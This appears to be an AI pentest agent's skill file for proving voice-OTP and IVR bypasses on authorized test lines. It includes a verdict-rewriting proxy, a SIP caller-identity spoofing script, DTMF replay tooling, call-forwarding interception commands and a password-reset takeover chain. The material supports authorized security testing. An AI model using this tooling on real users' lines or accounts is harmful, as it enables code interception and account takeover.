---
name: voice-otp-bypass
category: telecom
description: Executable procedure to prove a voice-OTP or IVR verification gate is bypassable on a program-provided test line, covering IVR menu traversal, voicemail and call-forwarding interception, DTMF capture and replay, caller-ID and number-format checks, re-enrollment and fallback abuse, and the chain to account takeover.
depends_on: [sms-verification]
---

# Voice OTP / IVR bypass

A voice channel is an out-of-band factor only while three things hold: the code reaches the
line and nobody else, the code is bound to one account and one action, and the server records
that the check passed. Every real finding in this class breaks at least one of those. The
usual break is not cryptography; it is a workflow that trusts possession of a phone number
that the attacker can obtain, borrow, forward, or claim by asserting it.

This skill tests the voice side of the authentication surface end to end: the request that
starts a voice challenge, the IVR menu that answers it, the line that receives it, the
verification call's state machine, and the protected action that is supposed to require it.
It produces four artifacts: the flow map, the accepted bypass with its raw request or call
transcript, the protected action completed without the check, and the named account whose
security boundary moved.

Use the sibling skills for the parts this one does not own. Code delivery by SMS and the
generic OTP model are `sms-verification`; the number-porting route to the same interception is
`sim-swap`; the downstream session and reset mechanics are `account-takeover`,
`password-reset-flow-attacks` and `session-security`.

## Authorization gate: only program-provided or consenting numbers

This class touches real people's phones. Calls and codes are not abstract HTTP requests. Run
the gate before the first INVITE or the first challenge request, and do not soften it because
the target's own test environment feels harmless.

1. A number may be used only when it is a test number the program provides, or a line whose
   owner has given recorded consent inside the engagement. The authorization record names the
   number in E.164 form, the owner, the engagement reference, and the maximum number of calls
   and codes you may generate. If you cannot name who authorized the number, stop.
2. A number found in recon, in a leak, in a support ticket, in a public directory, or bound to
   a real customer account is never a test number. Your own personal line is not a test number
   unless the program explicitly supplied it as one.
3. Caller-ID and SIP identity manipulation is limited to the program's own test IVR or test
   session border controller, where the program authorized it in writing. Spoofing identity
   at a third party is out of bounds and is regulated in many jurisdictions. Authorization for
   testing the application is not authorization to spoof a caller.
4. Record only what the finding needs. Keep the recording or transcript in the task's protected
   evidence tree, redact greetings and personal data, and never put audio, a live OTP, or a full
   number in a report body; use the last four digits in prose and the full value only in the
   authorization fact.
5. Respect the call budget. Voice challenges ring real handsets and cost the program money.
   State a per-test budget (for example three calls per hypothesis), stop at it, and write the
   count into the evidence.
6. When the flow would send a code to a line you are not authorized to control, stop and record
   the attempt as a fact. The finding is the design defect, not the call you did not make.

The standard for this class is strong: it must work for any user, not only for the account you
control. A bypass demonstrated only on an account whose number you already own is a
configuration note until the test line is enrolled as the second factor of a separate test
account that you do not otherwise control.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you see |
|---|---|---|
| Line possession mistaken for person | "Only the customer can receive this code" | The code reaches a line the attacker can read, forward, or claim |
| Voicemail as a private store | "Voicemail needs the owner's PIN" | OTP digit string audible in a voicemail, transcript, or greeting |
| Call forwarding set by the attacker | "Forwarding requires account access" | Conditional or unconditional forwarding to a second authorized test line moves the code |
| Simultaneous ring and find-me rules | "The primary handset answers" | A secondary or backup number rings first or receives the code |
| Circular verification channel | "We verify a new number by calling the old one" | The verification of a change arrives on the channel being changed |
| OTP verdict trusted client-side | "The server recorded that the code passed" | A tampered verify response advances the flow although the code was wrong |
| Code not bound to account | "This code belongs to that account" | A code minted for one test line accepts on another account |
| Code not bound to action or call | "Each code authorizes one thing" | The same digits complete a second action or a second call |
| No replay window | "One-time means once" | The code is accepted again minutes later, after logout, or in a new call |
| Verification state not persisted | "The session is marked verified" | The post-check session reaches protected actions without the server-side flag |
| Weak IVR knowledge checks | "Only the customer knows last four and birth year" | Those values arrive from public records, a data leak, or a sibling endpoint |
| Number normalization differential | "One canonical number is checked everywhere" | A second format reaches a different account or skips the enrollment check |
| Fallback downgrade | "Every fallback is equally strong" | Voice falls back to an email mailbox or a number the attacker added |
| Re-enrollment without re-verification | "Changing the number needs the old number" | A new number is accepted and then receives the code |
| Hidden IVR menu treated as protected | "Callers cannot find that menu" | An unlinked option or star sequence reaches line management |
| ANI treated as identity | "The network proves who is calling" | From, P-Asserted-Identity or Remote-Party-ID changes the IVR branch |
| Prompt injection into the human leg | "The agent verifies before acting" | The automated or outsourced operator resets on request, without the check |
| Enrollment oracle | "Registration does not disclose enrollment" | Start responses differ by whether a number is bound (record as a fact only) |
| Attempt counter on the wrong channel | "Voice had the same lockout as SMS" | Voice codes have no attempt limit or a reset on every new call |

## Attack surface

**Application side**
- Verification start, resend, check and status endpoints for the voice channel
- Phone-number add, change, verify, make-primary and remove endpoints
- Fallback selection, channel disable, backup-number and trusted-device settings
- Support and helpdesk request forms that reach the same reset state
- API and mobile endpoints that accept a number in a request body without a session binding

**Telephony side**
- The self-service portal or carrier app that owns the line's forwarding and voicemail
- The IVR number, its menu map, and the digits that reach protected actions
- The SIP edge, where identity headers are set and where the IVR branch is chosen
- Voicemail access, playback, greeting and notification settings
- Retail and partner APIs that a line or porting object is reachable through

**Delegated and support surfaces**
- Authorized-user and family-plan management
- Helpdesk workflows that accept a callback to any number
- Machine-to-machine endpoints that treat a number as an identifier only

## Decision tree

```
You have the app flow, an authorized test line and a second consenting line.
|
+- Is the protected action reachable only after a voice code?
|  +- No -> the class is IVR or line-management authorization; go to Test 6 and Test 4.
|  +- Yes
|     |
|     +- Can you read the code without the intended handset?
|     |  +- Forwarding or simultaneous ring change accepted -> Test 6, interception path.
|     |  +- Voicemail reachable or code left as a voicemail -> Test 6, replay path.
|     |  +- Neither -> the code is not interception-testable yet; continue below.
|     |
|     +- Does the server record that the code passed?
|     |  +- Response contains a client-only verdict -> Test 3, response tampering.
|     |  +- Session becomes privileged only after a valid code -> server-side, skip.
|     |
|     +- Is the code bound to the account, action and time?
|        +- Submit a code minted for the second test account -> Test 5.
|        +- Reuse the same digits for a second action or a later call -> Test 5.
|        +- Neither -> binding is present; move to enrollment.
|
+- Can you change where the code will be sent?
|  +- Phone add or change without old-line proof -> Test 7, re-enrollment.
|  +- Fallback selectable to a channel you control -> Test 7, downgrade.
|  +- Primary-number update accepted with a client flag -> Test 7.
|
+- Does the IVR itself authorize line management?
|  +- Menu option or star sequence reaches it -> Test 4, traversal.
|  +- Identity header changes the branch -> Test 4, ANI trust.
|  +- Neither -> Test 2 shows whether the voice challenge is even bound to a call.
|
+- Do all endpoints normalize the number the same way?
|  +- No -> Test 8, format matrix; a second account can be reached by a variant.
|  +- Yes -> the differential is closed.
|
+- Then the impact: whose account moved, which session, which data.
   -> Test 9, then the chain table and the evidence bar.
```

## Test 1: Reconstruct the flow before touching a phone

Transcription first. Read the recorded traffic, the client bundle and the provider's own
documentation, then write the state machine down. The point is to know which endpoint starts
the voice challenge, which one checks it, and which protected action depends on the check.

Pull the exact start request from the capture. Replace only the host and the test values.

```bash
# Request a voice challenge for the authorized test line, exactly as the web client does.
curl -sS -D /tmp/voice-start.h -o /tmp/voice-start.b \
  -X POST "https://app.example.test/api/v1/verification/voice/start" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"phone":"+15550100001","locale":"en-US","channel":"voice","purpose":"login"}'
sed -n '1,25p' /tmp/voice-start.h
python3 -m json.tool < /tmp/voice-start.b
```

Record in one line what the response hands back: a challenge id, a masked number, a length, a
retry counter, a `verified` flag, a session cookie, or nothing at all. That difference is what
Test 3 attacks.

Then list the verification-shaped endpoints in the flow, in order, from a HAR that the
tester's browser or the platform's own `browser_session` capture produced.

```python
#!/usr/bin/env python3
# List the voice verification calls in a HAR, in order, with the response fields that look
# like state. Usage: python3 har_voice_flow.py capture.har
import json, sys

HINTS = ("verif", "voice", "otp", "code", "challenge", "token", "phone", "msisdn")
STATE = ("verified", "status", "result", "success", "valid", "code", "channel", "attempts",
         "retry", "expires", "masked", "purpose")

def entries(path):
    doc = json.load(open(path, encoding="utf-8"))
    for e in doc.get("log", {}).get("entries", []):
        req = e.get("request", {})
        url = req.get("url", "")
        if not any(h in url.lower() for h in HINTS):
            continue
        body = (e.get("response", {}).get("content", {}) or {}).get("text", "") or ""
        keys = []
        try:
            data = json.loads(body)
            if isinstance(data, dict):
                keys = [k for k in data if any(s in k.lower() for s in STATE)]
        except ValueError:
            pass
        yield {
            "method": req.get("method"),
            "path": url.split("?")[0],
            "status": e.get("response", {}).get("status"),
            "state_fields": keys,
        }

if __name__ == "__main__":
    for i, row in enumerate(entries(sys.argv[1]), 1):
        print(i, row["method"], row["path"], row["status"], ",".join(row["state_fields"]))
```

Write the recovered flow as a fact with `record_fact` (summary: the channel, the endpoints and
where the verdict lives; detail: the field names; confidence: observed). Every later test cites
that fact instead of re-deriving the flow.

## Test 2: Prove the challenge actually reaches the authorized line

Before any bypass theory, establish the baseline. A voice code that a test line never receives
makes every later result uninterpretable.

```bash
B="https://app.example.test"
N="+15550100001"
for ch in voice sms email; do
  curl -sS -o /tmp/ch-$ch.b -w "$ch status=%{http_code} bytes=%{size_download} s=%{time_total}\n" \
    -X POST "$B/api/v1/verification/start" \
    -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
    -d "{\"phone\":\"$N\",\"channel\":\"$ch\",\"purpose\":\"login\"}"
done
grep -ho '"channel"[^,]*\|"sent"[^,]*\|"retry_after"[^,]*' /tmp/ch-*.b
```

Then confirm delivery on the instrument the program supplied: the test handset rings or the
voicemail notification arrives, within the program's stated delivery window. Write down three
numbers: how long delivery took, how many attempts the challenge allows, and what a wrong code
does to the counter.

A voice challenge with no attempt limit, or with a counter that resets on each new call, is
worth one measured probe: submit a wrong code on a fresh challenge, then another, and record
the response each time. Do not run a brute-force loop against a production challenge; the fact
"counter does not increment across calls" is the observation, not a millions-of-guesses attack.

## Test 3: Is the verdict server-side or client-side?

This is the highest-yield test in the class and the cheapest. Produce two comparable responses:
a failed check for a code that cannot exist, and a successful check for the real code that
arrived on the authorized test line. Use a fresh challenge for each, because a failed attempt
may consume the challenge and because the two responses should differ only in the code verdict.

```bash
# Attempt 1: a code that cannot exist, on its own challenge. Attempt 2: the real code the
# test line received, on a fresh challenge. Keep both raw responses.
curl -sS -o /tmp/check-bad.b -w "bad  status=%{http_code} bytes=%{size_download} s=%{time_total}\n" \
  -X POST "$B/api/v1/verification/voice/check" \
  -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
  -d "{\"challenge_id\":\"$CHALLENGE_1\",\"code\":\"000000\"}"
curl -sS -o /tmp/check-good.b -w "good status=%{http_code} bytes=%{size_download} s=%{time_total}\n" \
  -X POST "$B/api/v1/verification/voice/check" \
  -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
  -d "{\"challenge_id\":\"$CHALLENGE_2\",\"code\":\"$REAL_CODE\"}"
python3 - <<'PY'
import json
a = json.load(open("/tmp/check-bad.b", encoding="utf-8"))
b = json.load(open("/tmp/check-good.b", encoding="utf-8"))
keys = sorted(set(a) | set(b))
for k in keys:
    if a.get(k) != b.get(k):
        print("DIFF", k, "bad=", a.get(k), "good=", b.get(k))
print("EQUAL" if a == b else "DIFFERENT")
PY
```

Interpret the diff by what the *client* does with it. Read the client branch from the bundle
with `js_pipeline` or from the app's JS, and name the exact field the flow gates on:
`verified`, `status`, `success`, `result`, `code_valid`, `attempts_left`, `size`, `timeout`,
`actionResult`. If the branch is client-side, prove it by rewriting that one field on a wrong
code and observing the client issue a request that only a verified session may issue.

The rewrite is done with an intercepting proxy. The block below is the smallest working
rewriter: point the test client at it, and it forwards to the origin while mutating the verify
response. Use it only against the authorized test host.

```python
#!/usr/bin/env python3
# Rewrite the voice-verify response verdict on its way to the client.
# Client must be routed through 127.0.0.1:8082, for example a test build whose base URL
# points here, or a browser profile with this host as its HTTP proxy.
import http.server, json, ssl, urllib.error, urllib.request

ORIGIN = "https://app.example.test"
REWRITE_PATH = "/api/v1/verification/voice/check"
SWAP = {"verified": True, "status": "approved", "result": "ok", "code_valid": True,
        "success": True}

class Handler(http.server.BaseHTTPRequestHandler):
    def _proxy(self, method):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length) if length else None
        req = urllib.request.Request(ORIGIN + self.path, data=body, method=method)
        for name, value in self.headers.items():
            if name.lower() not in ("host", "content-length", "accept-encoding"):
                req.add_header(name, value)
        try:
            with urllib.request.urlopen(req, timeout=30,
                                        context=ssl.create_default_context()) as resp:
                status, payload = resp.status, resp.read()
        except urllib.error.HTTPError as err:
            status, payload = err.code, err.read()
        if self.path.split("?")[0] == REWRITE_PATH:
            try:
                data = json.loads(payload)
                if isinstance(data, dict):
                    for key, value in SWAP.items():
                        if key in data:
                            data[key] = value
                    payload = json.dumps(data).encode()
            except ValueError:
                pass
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    def do_GET(self):
        self._proxy("GET")

    def do_POST(self):
        self._proxy("POST")

    def log_message(self, *args):
        pass

http.server.HTTPServer(("127.0.0.1", 8082), Handler).serve_forever()
```

The finding is not "the field flipped". It is: with a wrong code and the flipped field, the
client proceeds and the server accepts the resulting protected request. If the server rejects
that follow-up request, the client is defeated but the account is not, and the result is a
hardening fact, not a finding.

## Test 4: IVR menu traversal and caller identity

The IVR is a second authentication surface with its own menu grammar, and it is rarely tested
with the same rigor as the web flow. Map it from the program's test IVR only.

Start with the menu map: call the test IVR, listen to every top-level option, then try the
conventional management paths on the same test line. What you are looking for is an option that
changes line state (forwarding, voicemail PIN, callback number, port-out lock) without the
account PIN, or a menu that treats the caller's asserted number as authenticated.

The block below sends one INVITE to the program's test IVR and then a digit string as SIP INFO
DTMF. It sets the identity headers a carrier edge might trust. It sends no audio, so it works
for menu and identity tests; use the tone generator in Test 5 through a softphone when the IVR
only accepts in-band tones.

```python
#!/usr/bin/env python3
# One SIP dialog against the program's test IVR: INVITE, ACK, SIP INFO DTMF, BYE.
# Env: IVR_HOST, IVR_PORT (default 5060), IVR_FROM (authorized test identity),
#      IVR_PAI (optional), IVR_DIGITS (for example "1*2").
import os, socket, time, uuid

HOST = os.environ["IVR_HOST"]
PORT = int(os.environ.get("IVR_PORT", "5060"))
FROM = os.environ.get("IVR_FROM", "sip:test@test.invalid")
PAI = os.environ.get("IVR_PAI", "")
DIGITS = os.environ.get("IVR_DIGITS", "")

def packet(branch, cseq, method, call_id, from_tag, to_tag="", body="", extra=""):
    to = "<sip:ivr@%s>" % HOST
    if to_tag:
        to += ";tag=%s" % to_tag
    lines = [
        "%s sip:ivr@%s:%d SIP/2.0" % (method, HOST, PORT),
        "Via: SIP/2.0/UDP 127.0.0.1:5061;branch=%s" % branch,
        "Max-Forwards: 70",
        "From: <%s>;tag=%s" % (FROM, from_tag),
        "To: %s" % to,
        "Call-ID: %s" % call_id,
        "CSeq: %d %s" % (cseq, method),
        "Contact: <sip:probe@127.0.0.1:5061>",
        "User-Agent: obsidra-ivr-probe",
    ]
    if PAI:
        lines.append("P-Asserted-Identity: <%s>" % PAI)
    if extra:
        lines.append(extra)
    if body:
        lines += ["Content-Type: application/dtmf-relay",
                  "Content-Length: %d" % len(body)]
        return ("\r\n".join(lines) + "\r\n\r\n" + body).encode()
    lines.append("Content-Length: 0")
    return ("\r\n".join(lines) + "\r\n\r\n").encode()

def main():
    call_id = str(uuid.uuid4())
    from_tag = uuid.uuid4().hex[:8]
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("127.0.0.1", 5061))
    sock.settimeout(8)

    def exchange(pkt):
        sock.sendto(pkt, (HOST, PORT))
        try:
            data, _ = sock.recvfrom(65535)
        except socket.timeout:
            return "TIMEOUT", ""
        text = data.decode("utf-8", "replace")
        return text.split("\r\n", 1)[0], text

    first, reply = exchange(packet("z9hG4bK" + uuid.uuid4().hex[:10], 1,
                                   "INVITE", call_id, from_tag))
    print("INVITE", first)
    if not first.startswith("SIP/2.0 200"):
        print(reply[:900])
        return
    to_tag = ""
    for line in reply.split("\r\n"):
        if line.lower().startswith("to:") and "tag=" in line:
            to_tag = line.rsplit("tag=", 1)[1].strip()
    exchange(packet("z9hG4bK" + uuid.uuid4().hex[:10], 2, "ACK", call_id, from_tag, to_tag))
    cseq = 3
    for digit in DIGITS:
        body = "Signal=%s\r\nDuration=160\r\n" % digit
        first, _ = exchange(packet("z9hG4bK" + uuid.uuid4().hex[:10], cseq,
                                   "INFO", call_id, from_tag, to_tag, body))
        print("INFO", digit, first)
        cseq += 1
        time.sleep(0.4)
    exchange(packet("z9hG4bK" + uuid.uuid4().hex[:10], cseq, "BYE",
                    call_id, from_tag, to_tag))
    sock.close()
    print("BYE sent")

if __name__ == "__main__":
    main()
```

Run it three times against the same menu, changing only the asserted identity, and record the
first prompt or the branch taken each time:

```bash
IVR_HOST=ivr.test.example IVR_FROM='sip:+15550100001@test.invalid' IVR_DIGITS='1' \
  python3 ivr_probe.py
IVR_HOST=ivr.test.example IVR_FROM='sip:anonymous@anonymous.invalid' IVR_DIGITS='1' \
  python3 ivr_probe.py
IVR_HOST=ivr.test.example IVR_FROM='sip:+15550100001@test.invalid' \
  IVR_PAI='sip:+15550100009@test.invalid' IVR_DIGITS='1' python3 ivr_probe.py
```

A branch or prompt that changes with the asserted number proves the IVR treats the header as
identity. The follow-up question is whether that branch reaches a state change: set forwarding,
reset the voicemail PIN, or read account details. Only then is it a finding, and only on the
test line.

The honest limit: a 401 or 403 to a spoofed INVITE is a correctly rejecting edge, and the test
is over. Never send an asserted identity belonging to a real subscriber; use the program's test
identities only.

## Test 5: DTMF capture, tone regeneration and replay

Voice codes are typed, read aloud, or generated as DTMF. If the IVR path includes a DTMF step
that carries a code or a PIN, the digits are replayable data. Two questions decide the finding:
is the code accepted a second time, and is it accepted in a different call or for a different
action?

First, generate tones for any digit string, so you can replay a captured sequence through a
softphone or an audio path the program provided. Stdlib only, no dependencies.

```python
#!/usr/bin/env python3
# DTMF WAV generator. Usage: python3 dtmf_wav.py "1234#" out.wav
import math, struct, sys, wave

ROWS = {"1": (697, 1209), "2": (697, 1336), "3": (697, 1477),
        "4": (770, 1209), "5": (770, 1336), "6": (770, 1477),
        "7": (852, 1209), "8": (852, 1336), "9": (852, 1477),
        "*": (941, 1209), "0": (941, 1336), "#": (941, 1477)}
RATE = 8000

def samples(f1, f2, ms, amp=9000):
    n = int(RATE * ms / 1000)
    for i in range(n):
        left = math.sin(2 * math.pi * f1 * i / RATE)
        right = math.sin(2 * math.pi * f2 * i / RATE)
        yield int(amp * (left + right) / 2)

def write(digits, path, on_ms=90, off_ms=70):
    with wave.open(path, "wb") as out:
        out.setnchannels(1)
        out.setsampwidth(2)
        out.setframerate(RATE)
        for digit in digits:
            if digit not in ROWS:
                continue
            tone = b"".join(struct.pack("<h", s) for s in samples(*ROWS[digit], on_ms))
            gap = b"\x00\x00" * int(RATE * off_ms / 1000)
            out.writeframes(tone + gap)

if __name__ == "__main__":
    write(sys.argv[1], sys.argv[2])
    print("wrote", sys.argv[2], "for", len(sys.argv[1]), "digits")
```

Then run the replay battery. Each probe is one authorized call to the test IVR, with the code
from the previous authorized call:

1. Same code, same call, immediately again: accepted twice means the IVR does not consume it.
2. Same code, new call, same test line: accepted means the code is not bound to the call.
3. Same code, second test account or second test line: accepted means the code is not bound to
   the account. This is the strong form and the one worth a finding.
4. Same code after the protected action completed: accepted means there is no one-time state.
5. Same code after a logout or a new session: accepted means the code is not bound to a session.

For the "capture the digits" half: if the program provided a recorded test call or a transcript,
extract digit runs from it rather than transcribing by ear.

```python
#!/usr/bin/env python3
# Candidate codes from an authorized transcript or speech-to-text output.
import re, sys

text = open(sys.argv[1], encoding="utf-8").read()
candidates = []
for match in re.finditer(r"(?<!\d)(\d{4,8})(?!\d)", text):
    value = match.group(1)
    if value not in candidates:
        candidates.append(value)
for value in candidates:
    print(value)
print("candidates:", len(candidates))
```

A round number like an account balance or a timestamp will appear in the same text; the paired
negative probe is what separates a code from a number that happened to be spoken. Submit the
candidate with one letter wrong and confirm it is rejected, then with the right value and
confirm it is accepted. That pair is the proof that the digits are the factor.

## Test 6: Voicemail and call-forwarding interception

This is the practical route to the code without porting anything. A code left as a voicemail, or
forwarded by a rule the attacker can set, arrives at a line the attacker reads.

First, read the line's forwarding state through the carrier self-service API, using the account
and test line the program provided.

```bash
B="https://selfcare.example.test"
A="Authorization: Bearer $SELFCARE"
# Current forwarding and voicemail state for the authorized test line.
curl -sS "$B/api/lines/$LINE_ID/forwarding" -H "$A"
curl -sS "$B/api/lines/$LINE_ID/voicemail" -H "$A"
```

Then test the two interception paths, each on the test line only:

```bash
# Path A: conditional forwarding to the second authorized test line.
curl -sS -X PUT "$B/api/lines/$LINE_ID/forwarding" -H "$A" \
  -H "Content-Type: application/json" \
  -d '{"type":"conditional","condition":"no_answer","destination":"+15550100002","ring_seconds":15}'

# Path B: unconditional forwarding, then restore the state at the end.
curl -sS -X PUT "$B/api/lines/$LINE_ID/forwarding" -H "$A" \
  -H "Content-Type: application/json" \
  -d '{"type":"unconditional","destination":"+15550100002"}'

# Voicemail PIN change without the old PIN, and playback of the mailbox.
curl -sS -X POST "$B/api/lines/$LINE_ID/voicemail/pin" -H "$A" \
  -H "Content-Type: application/json" -d '{"pin":"482913"}'
curl -sS "$B/api/lines/$LINE_ID/voicemail/messages" -H "$A"
```

The proof sequence, in order and with the call budget written down:

1. Set the forwarding rule to the second consenting test line.
2. Request a voice challenge for the test account bound to the first test line.
3. Confirm the second line received the call and the code, and the first did not.
4. Restore the forwarding state to what it was before the test.

If the carrier accepts the forwarding change only after a valid account login, that is not a
bypass; it becomes one only when combined with a login bypass, or when the change needs nothing
more than the line's own number and a weak PIN.

For voicemail, answer one question: does a voice challenge deposit its digits into the mailbox,
and can you read that mailbox without the owner's PIN? The strongest shape is a mailbox whose
PIN is the line's last four digits or a default, with playback reachable from the number
itself. Weaker but still real: a notification email or transcript delivered to an address the
attacker controls, which belongs to Test 7.

## Test 7: Fallback downgrade and re-enrollment

Most voice-OTP bypasses are not a broken code; they are a broken enrollment workflow that lets
the attacker move where the code goes. Test the phone-management endpoints with the paired
request pattern: the legitimate request and the one with the verification step removed or with
the client-only flag flipped.

```bash
B="https://app.example.test"
# Add a second (consenting) test line as the primary number, with and without the code field.
curl -sS -o /tmp/phone-a.b -w "with-code status=%{http_code}\n" \
  -X POST "$B/api/v1/account/phones" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"phone":"+15550100002","primary":true,"verification_code":"000000"}'
curl -sS -o /tmp/phone-b.b -w "no-code   status=%{http_code}\n" \
  -X POST "$B/api/v1/account/phones" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"phone":"+15550100002","primary":true}'
diff <(python3 -m json.tool /tmp/phone-a.b) <(python3 -m json.tool /tmp/phone-b.b)

# Fallback channel selection and voice disable.
curl -sS -X PUT "$B/api/v1/account/security" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"fallback_channel":"email","voice_otp_enabled":false}'
```

The four things to look for, in order of strength:

1. A phone change that takes effect without any code sent to the old number, after which the
   new number receives the next challenge. This is a full bypass on its own.
2. A phone change that requires a code, but the code is sent to the *new* number, so the
   attacker supplies their own line and completes it.
3. A fallback selector that accepts a channel the attacker controls, for example an email
   mailbox the attacker added earlier through a separate weak flow, or a backup number with no
   verification.
4. A client-supplied flag, such as `verified` or `primary`, that the server reads for the
   authorization decision. Read the bundle with `js_pipeline` and test the raw endpoint rather
   than the rendered form.

Use `obsidra_test_account` for the mailbox half of a fallback chain: `action="email_check"` with
`subject_contains` and `otp_regex` reads the code from the test account's own mailbox, which is
exactly what an attacker with the fallback route would do. Do not test this against a mailbox
you do not own.

State restoration matters here. If you changed a number or a forwarding rule on the test line,
put it back and say so in the evidence, so the program is not left with a broken test line.

## Test 8: Number-format and identifier differentials

A phone number has many legal spellings and every service normalizes differently. A second
verification path keyed on the raw string, or a lookup that canonicalizes in one place and not
another, produces an account-matching bypass. Generate the variants mechanically and compare
the response, never by hand.

```python
#!/usr/bin/env python3
# Request the voice challenge with each legal spelling of the same authorized test number
# and report status plus the response fields that differ.
import json, os, urllib.error, urllib.request

BASE = os.environ["APP_BASE"]
TOKEN = os.environ["TOKEN"]
NUMBER = os.environ["TEST_NUMBER"]  # E.164, program-provided
D = NUMBER.lstrip("+")

def variants():
    yield "e164", "+" + D
    yield "digits", D
    yield "iana", "00" + D
    yield "national", "(" + D[1:4] + ") " + D[4:7] + "-" + D[7:]
    yield "dashed", D[0] + "-" + D[1:4] + "-" + D[4:7] + "-" + D[7:]
    yield "spaced", "+" + D[0] + " " + D[1:4] + " " + D[4:7] + " " + D[7:]

def request(phone):
    body = json.dumps({"phone": phone, "channel": "voice", "purpose": "login"}).encode()
    req = urllib.request.Request(BASE + "/api/v1/verification/start", data=body,
                                 headers={"Content-Type": "application/json",
                                          "Authorization": "Bearer " + TOKEN})
    try:
        with urllib.request.urlopen(req, timeout=20) as resp:
            return resp.status, resp.read(300).decode("utf-8", "replace")
    except urllib.error.HTTPError as err:
        return err.code, err.read(300).decode("utf-8", "replace")

if __name__ == "__main__":
    for label, phone in variants():
        status, text = request(phone)
        print(label, status, " ".join(text.split())[:200])
```

Each accepted variant may place a call, so cap the matrix at the six spellings above and state
the call count. Two outcomes are interesting:

- A spelling that produces a different challenge, a different masked number, or a different
  account context. That is a normalization split, and if it exposes another account's state it
  is a real finding. If both spellings reach the same subscriber, it is not.
- A spelling accepted by the challenge endpoint but rejected by the enrollment endpoint (or the
  reverse). The disagreement is the primitive; chain it into Test 7 to move the code.

Apply the same idea to the other identifiers in the flow: a challenge id versus a challenge
token, a masked number versus the full number, an account number versus a line id, a user id
versus a phone number. Wherever one endpoint accepts an identifier that another treats as
sensitive, the pair is worth one request.

## Test 9: Chain to account takeover

The bypass only becomes a paid finding at the end of a chain. Prove the chain against two
program-provided test accounts: account A, bound to the first authorized test line, and
account B, whose data you will reach. The strong claim is that a code you obtained through the
bypass authorizes a change on an account you do not otherwise control.

```bash
B="https://app.example.test"
# 1. Start a reset for the target test account whose number is the authorized test line.
curl -sS -X POST "$B/api/auth/password/reset/start" -H "Content-Type: application/json" \
  -d '{"phone":"+15550100001"}'

# 2. Obtain the code through the interception route proven earlier (forwarded line,
#    voicemail transcript, or replay), then complete the reset.
curl -sS -o /tmp/reset.b -w "reset status=%{http_code}\n" \
  -X POST "$B/api/auth/password/reset/complete" -H "Content-Type: application/json" \
  -d "{\"phone\":\"+15550100001\",\"code\":\"$CODE\",\"new_password\":\"$NEWPW\"}"

# 3. Log in with the new credential and read a protected object that proves whose session
#    this is: the profile email and the account id are enough.
curl -sS "$B/api/v1/me" -H "Authorization: Bearer $SESSION"
```

The impact statement names the boundary crossed, not the request that crossed it: a session on
an account whose owner did not authorize it, access to that account's data, and the duration
(the attacker can repeat it while the weakened path exists). If the chain stops at "the code
arrived on my own second line", it has not crossed a boundary and is not reportable as ATO.

Severity discipline for this class: a verified bypass that reaches another test account's
session is high; the same bypass on a flow that only mails a notification is a fact. A bypass
that needs the victim to interact, answer a call, or reset something first is a different and
weaker chain; state the precondition in the report instead of hiding it.

## Validation

Before the report, the following must all be true and recorded.

1. The flow is written down: the start endpoint, the challenge artifact, the check endpoint,
   the protected action, and where the verdict is stored. Without the map, a response diff is
   not an explanation.
2. The bypass is accepted, not merely sent. The wrong code plus the tampered response, or the
   replayed digits, produced a server-side effect: a privileged follow-up request, a completed
   reset, or a changed line state.
3. The test line is the program-provided one, and the authorization record names it. The
   second line used for interception is also authorized and belongs to the same engagement.
4. The negative pair exists: the unmodified wrong code is rejected, the unmodified flow blocks
   the protected action, and the second test account's data is unchanged until the bypass runs.
5. The code is bound to nothing: if the finding is "code not bound to the account", the same
   digits were accepted on account B after being minted for account A, with both ids shown.
6. The protected action is the end of the chain, not an intermediate signal. A `verified`
   field, a successful check response, or a menu that was reached is an intermediate.
7. The call and code counts are stated, inside the budget, and the test line was restored to
   its prior forwarding, voicemail and number state.
8. If a server-side guard exists, the exact condition that defeats it is named: the field, the
   channel, the format variant, or the re-enrollment step.

## False positives

- A code delivered to a number you own is not interception. Until the code reaches a line you
  are not entitled to, or the same bypass works on a second account, the class is not proven.
- A menu that reads public account information is not a bypass. The protected action must be a
  state change or a disclosure of another principal's data.
- A wrong code that is rejected, while the response merely looks different from the success
  case, is normal. The client-side verdict is a finding only when the client proceeds and the
  server accepts what follows.
- A code accepted twice inside the same live call or the same session may be intentional
  idempotency, not a defect. Report reuse only when it crosses the action, the call, the account
  or the session boundary.
- A four-digit code is not automatically weak. Weakness needs the attempt limit, the lockout
  and the channel budget measured; a code with a counter that blocks after three tries is
  doing its job.
- "No rate limit" alone is a blocked class. Do not file it; measure the counter, then find the
  takeover or record a fact.
- Voice OTP arriving as a voicemail is only a finding when the mailbox is reachable without the
  owner or the notification goes to an address the attacker controls. Leaving a code in a
  protected mailbox is not a defect.
- Forwarding you set on your own test line is expected product behavior. It is a finding only
  when the change required no proper authorization, or when it combines with another bypass to
  reach a different account.
- A number-format variant that reaches the same subscriber is a normalization observation, not
  a split. Require a different account context or a different enrollment decision.
- A 401, 403, timeout or 500 is not a bypass. Absence of a response is absence of evidence.
- A different server error for one variant can be an input-validation difference with no
  security meaning; reproduce it and show that it changes the decision, not just the message.
- A session that is already privileged before the check means the check is decorative, which is
  a finding, but a session that is privileged because the account had MFA disabled earlier is
  a different configuration story. Name the account state you started from.
- The program's own test IVR rejecting an asserted identity is the control working. Do not
  report the test-number mask or the enumeration of enrolled numbers as findings.
- A legitimate reset that you completed on your own test account with its own code is not
  account takeover. Two principals are required for the strong claim.

## Chain to impact

| Chain | Steps | Severity shape |
|---|---|---|
| Voice OTP to ATO | The code is intercepted or replayed, then the reset or login completes on the target test account | High |
| Client verdict tampering | A wrong code plus a tampered verdict yields a session the server treats as verified | High |
| Forwarding interception | A forwarding rule the attacker can set moves the voice code to an attacker line, then a password or email change completes | High |
